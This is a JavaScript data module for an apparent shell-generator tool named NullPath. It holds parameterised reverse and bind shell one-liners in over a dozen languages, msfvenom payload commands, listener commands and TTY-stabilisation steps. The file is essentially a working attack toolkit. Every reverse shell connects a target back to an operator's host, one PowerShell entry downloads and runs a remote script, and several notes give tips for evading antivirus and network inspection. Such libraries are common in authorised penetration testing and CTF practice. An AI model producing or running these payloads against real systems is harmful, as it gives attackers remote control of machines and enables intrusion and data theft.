// ============================================================
// NullPath — Reverse / Bind Shell + MSFVenom Payload Library
// ------------------------------------------------------------
// Templates are functions of (ip, port, shell). Kept as a
// separate data module so the generator page stays presentational.
// ============================================================

// Reverse shells — the operator connects back to `ip:port`.
export const reverseShells = [
  { name: 'Bash -i',        tag: 'bash',   note: 'Classic interactive bash. Fails on restricted /bin/sh — try Bash /dev/tcp instead.',
    cmd: (ip, port, sh) => `${sh} -i >& /dev/tcp/${ip}/${port} 0>&1` },
  { name: 'Bash /dev/tcp',  tag: 'bash',   note: 'Uses bash procfs. Works when nc is absent.',
    cmd: (ip, port) => `0<&196;exec 196<>/dev/tcp/${ip}/${port}; bash <&196 >&196 2>&196` },
  { name: 'Bash read line', tag: 'bash',   note: 'Alternate loop form; survives some AV signatures.',
    cmd: (ip, port) => `exec 5<>/dev/tcp/${ip}/${port};cat <&5 | while read line; do $line 2>&5 >&5; done` },
  { name: 'sh mkfifo (nc)', tag: 'nc',     note: 'Named-pipe trick — the most portable netcat reverse shell.',
    cmd: (ip, port, sh) => `rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|${sh} -i 2>&1|nc ${ip} ${port} >/tmp/f` },
  { name: 'nc -e',          tag: 'nc',     note: 'Only works on netcat builds compiled with -e (rare on modern distros).',
    cmd: (ip, port, sh) => `nc ${ip} ${port} -e ${sh}` },
  { name: 'ncat -e',        tag: 'nc',     note: 'ncat (from nmap) supports -e reliably. Add --ssl for encrypted transport.',
    cmd: (ip, port, sh) => `ncat ${ip} ${port} -e ${sh}` },
  { name: 'ncat.exe -e',    tag: 'windows',note: 'Drop ncat.exe on a Windows host, then catch on Linux.',
    cmd: (ip, port) => `ncat.exe ${ip} ${port} -e cmd.exe` },
  { name: 'Python3',        tag: 'python', note: 'One-liner; works on almost every Linux target with python3.',
    cmd: (ip, port, sh) => `python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect(("${ip}",${port}));[os.dup2(s.fileno(),f) for f in(0,1,2)];subprocess.call(["${sh}","-i"])'` },
  { name: 'Python3 pty',    tag: 'python', note: 'Spawns a pseudo-terminal — gives a far more stable shell up front.',
    cmd: (ip, port, sh) => `python3 -c 'import socket,os,pty;s=socket.socket();s.connect(("${ip}",${port}));[os.dup2(s.fileno(),f) for f in(0,1,2)];pty.spawn("${sh}")'` },
  { name: 'PHP exec',       tag: 'php',    note: 'For web shells / LFI-to-RCE. Requires exec() enabled.',
    cmd: (ip, port, sh) => `php -r '$sock=fsockopen("${ip}",${port});exec("${sh} -i <&3 >&3 2>&3");'` },
  { name: 'PHP system',     tag: 'php',    note: 'Fallback using system() instead of exec().',
    cmd: (ip, port, sh) => `php -r '$sock=fsockopen("${ip}",${port});system("${sh} -i <&3 >&3 2>&3");'` },
  { name: 'Perl',           tag: 'perl',   note: 'Ubiquitous on older Unix and appliance targets.',
    cmd: (ip, port, sh) => `perl -e 'use Socket;$i="${ip}";$p=${port};socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("${sh} -i");};'` },
  { name: 'Ruby',           tag: 'ruby',   note: 'Handy on Rails / Metasploit boxes where ruby is present.',
    cmd: (ip, port, sh) => `ruby -rsocket -e'f=TCPSocket.open("${ip}",${port}).to_i;exec sprintf("${sh} -i <&%d >&%d 2>&%d",f,f,f)'` },
  { name: 'Golang',         tag: 'go',     note: 'Compile-free via `go run`; useful on dev boxes.',
    cmd: (ip, port, sh) => `echo 'package main;import"os/exec";import"net";func main(){c,_:=net.Dial("tcp","${ip}:${port}");cmd:=exec.Command("${sh}");cmd.Stdin=c;cmd.Stdout=c;cmd.Stderr=c;cmd.Run()}' > /tmp/t.go && go run /tmp/t.go` },
  { name: 'Awk',            tag: 'awk',    note: 'No interpreter dependency beyond awk itself.',
    cmd: (ip, port) => `awk 'BEGIN {s = "/inet/tcp/0/${ip}/${port}"; while(42) { do{ printf "shell>" |& s; s |& getline c; if(c){ while ((c |& getline) > 0) print $0 |& s; close(c); } } while(c != "exit") close(s); }}' /dev/null` },
  { name: 'socat (TTY)',    tag: 'socat',  note: 'Gives a fully interactive PTY. Pair with the socat listener below.',
    cmd: (ip, port) => `socat TCP:${ip}:${port} EXEC:'bash -li',pty,stderr,setsid,sigint,sane` },
  { name: 'Node.js',        tag: 'node',   note: 'For Node targets / JS injection footholds.',
    cmd: (ip, port, sh) => `require('child_process').exec('nc -e ${sh} ${ip} ${port}')` },
  { name: 'Lua',            tag: 'lua',    note: 'Appears on embedded devices, Nmap NSE, Redis Lua sandbox escapes.',
    cmd: (ip, port, sh) => `lua -e "require('socket');require('os');t=socket.tcp();t:connect('${ip}','${port}');os.execute('${sh} -i <&3 >&3 2>&3');"` },
  { name: 'Telnet',         tag: 'telnet', note: 'Two-FIFO trick when only telnet is available.',
    cmd: (ip, port, sh) => `TF=$(mktemp -u);mkfifo $TF && telnet ${ip} ${port} 0<$TF | ${sh} 1>$TF` },
  { name: 'PowerShell #1',  tag: 'powershell', note: 'TCPClient one-liner. Run from cmd via powershell -nop -c "…".',
    cmd: (ip, port) => `powershell -nop -c "$c=New-Object System.Net.Sockets.TCPClient('${ip}',${port});$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0){$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$r=(iex $d 2>&1|Out-String);$sb=([text.encoding]::ASCII).GetBytes($r+'PS '+(pwd).Path+'> ');$s.Write($sb,0,$sb.Length);$s.Flush()};$c.Close()"` },
  { name: 'PowerShell (IEX)', tag: 'powershell', note: 'Downloads & runs a PS reverse shell from your box (host it with an HTTP server).',
    cmd: (ip, port) => `powershell -nop -w hidden -c "IEX(New-Object Net.WebClient).DownloadString('http://${ip}/shell.ps1')"` },
];

// Bind shells — the operator connects TO the victim on `port`.
export const bindShells = [
  { name: 'nc bind (mkfifo)', tag: 'nc',     note: 'Victim listens; you connect with `nc VICTIM PORT`.',
    cmd: (ip, port, sh) => `rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|${sh} -i 2>&1|nc -lvp ${port} >/tmp/f` },
  { name: 'ncat bind',        tag: 'nc',     note: 'ncat listener executing a shell.',
    cmd: (ip, port, sh) => `ncat -lvp ${port} -e ${sh}` },
  { name: 'Python3 bind',     tag: 'python', note: 'Portable bind shell in pure python3.',
    cmd: (ip, port, sh) => `python3 -c 'import socket,os,pty;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.setsockopt(socket.SOL_SOCKET,socket.SO_REUSEADDR,1);s.bind(("0.0.0.0",${port}));s.listen(1);c,a=s.accept();[os.dup2(c.fileno(),f) for f in(0,1,2)];pty.spawn("${sh}")'` },
  { name: 'PowerShell bind',  tag: 'powershell', note: 'Windows bind shell; connect with `nc VICTIM PORT`.',
    cmd: (ip, port) => `powershell -nop -c "$l=New-Object System.Net.Sockets.TcpListener('0.0.0.0',${port});$l.Start();$c=$l.AcceptTcpClient();$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0){$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$r=(iex $d 2>&1|Out-String);$sb=([text.encoding]::ASCII).GetBytes($r+'PS> ');$s.Write($sb,0,$sb.Length);$s.Flush()}"` },
];

// MSFVenom payload generators.
export const msfvenom = [
  { name: 'Windows x64 (staged meterpreter)', tag: 'exe',
    cmd: (ip, port) => `msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=${ip} LPORT=${port} -f exe -o shell.exe`,
    note: 'Catch with exploit/multi/handler, payload windows/x64/meterpreter/reverse_tcp.' },
  { name: 'Windows x86 (stageless shell)', tag: 'exe',
    cmd: (ip, port) => `msfvenom -p windows/shell_reverse_tcp LHOST=${ip} LPORT=${port} -f exe -o shell.exe`,
    note: 'Stageless — catch with a plain nc listener, no handler needed.' },
  { name: 'Linux x64 (ELF meterpreter)', tag: 'elf',
    cmd: (ip, port) => `msfvenom -p linux/x64/meterpreter/reverse_tcp LHOST=${ip} LPORT=${port} -f elf -o shell.elf`,
    note: 'chmod +x shell.elf on the target before running.' },
  { name: 'PHP meterpreter', tag: 'php',
    cmd: (ip, port) => `msfvenom -p php/meterpreter_reverse_tcp LHOST=${ip} LPORT=${port} -f raw -o shell.php`,
    note: 'Prepend `<?php` if the raw output lacks it before uploading.' },
  { name: 'JSP (WAR)', tag: 'war',
    cmd: (ip, port) => `msfvenom -p java/jsp_shell_reverse_tcp LHOST=${ip} LPORT=${port} -f war -o shell.war`,
    note: 'Deploy on Tomcat manager; stageless — catch with nc.' },
  { name: 'ASPX', tag: 'aspx',
    cmd: (ip, port) => `msfvenom -p windows/x64/shell_reverse_tcp LHOST=${ip} LPORT=${port} -f aspx -o shell.aspx`,
    note: 'For IIS upload/exec footholds.' },
  { name: 'Python', tag: 'python',
    cmd: (ip, port) => `msfvenom -p python/meterpreter_reverse_tcp LHOST=${ip} LPORT=${port} -f raw -o shell.py`,
    note: 'Run with `python shell.py` on the target.' },
  { name: 'Linux ELF-SO (shared lib)', tag: 'so',
    cmd: (ip, port) => `msfvenom -p linux/x64/meterpreter/reverse_tcp LHOST=${ip} LPORT=${port} -f elf-so -o shell.so`,
    note: 'Useful for LD_PRELOAD / library-injection privesc.' },
];

// Listeners — where you catch the callback.
export const listeners = [
  { name: 'netcat',        tag: 'nc',    note: 'The default catch-all listener.',
    cmd: (ip, port) => `nc -lvnp ${port}` },
  { name: 'rlwrap + nc',   tag: 'nc',    note: 'Adds readline: arrow-key history & line editing in the caught shell.',
    cmd: (ip, port) => `rlwrap -cAr nc -lvnp ${port}` },
  { name: 'ncat (SSL)',    tag: 'ncat',  note: 'Encrypted listener — pair with an --ssl payload to beat inspection.',
    cmd: (ip, port) => `ncat --ssl -lvnp ${port}` },
  { name: 'pwncat-cs',     tag: 'pwncat',note: 'Auto-stabilises the shell, adds upload/download, persistence.',
    cmd: (ip, port) => `pwncat-cs -lp ${port}` },
  { name: 'socat (full TTY)', tag: 'socat', note: 'Catches the socat TTY reverse shell for a real terminal.',
    cmd: (ip, port) => `socat file:\`tty\`,raw,echo=0 TCP-L:${port}` },
  { name: 'Metasploit multi/handler', tag: 'msf', note: 'For meterpreter / staged payloads.',
    cmd: (ip, port) => `msfconsole -q -x "use exploit/multi/handler; set payload windows/x64/meterpreter/reverse_tcp; set LHOST ${ip}; set LPORT ${port}; set ExitOnSession false; exploit -j"` },
];

// TTY upgrade sequences (post-foothold shell stabilisation).
export const ttyUpgrade = [
  { name: 'Python PTY (step 1)', tag: 'python',
    cmd: () => `python3 -c 'import pty;pty.spawn("/bin/bash")'`,
    note: 'Spawns a PTY. Then background with Ctrl-Z.' },
  { name: 'Stabilise (step 2)', tag: 'local',
    cmd: () => `stty raw -echo; fg`,
    note: 'Run on YOUR box after Ctrl-Z, then press Enter twice.' },
  { name: 'Fix term (step 3)', tag: 'target',
    cmd: () => `export TERM=xterm; export SHELL=bash; stty rows 38 columns 116`,
    note: 'Back in the shell: enables clear, vim, and correct size (adjust rows/columns to your terminal).' },
  { name: 'script fallback', tag: 'target',
    cmd: () => `script /dev/null -c bash`,
    note: 'When python is unavailable — instant PTY via util-linux `script`.' },
  { name: 'Get terminal size', tag: 'local',
    cmd: () => `stty size`,
    note: 'Run on YOUR box first to read rows/columns for step 3.' },
];
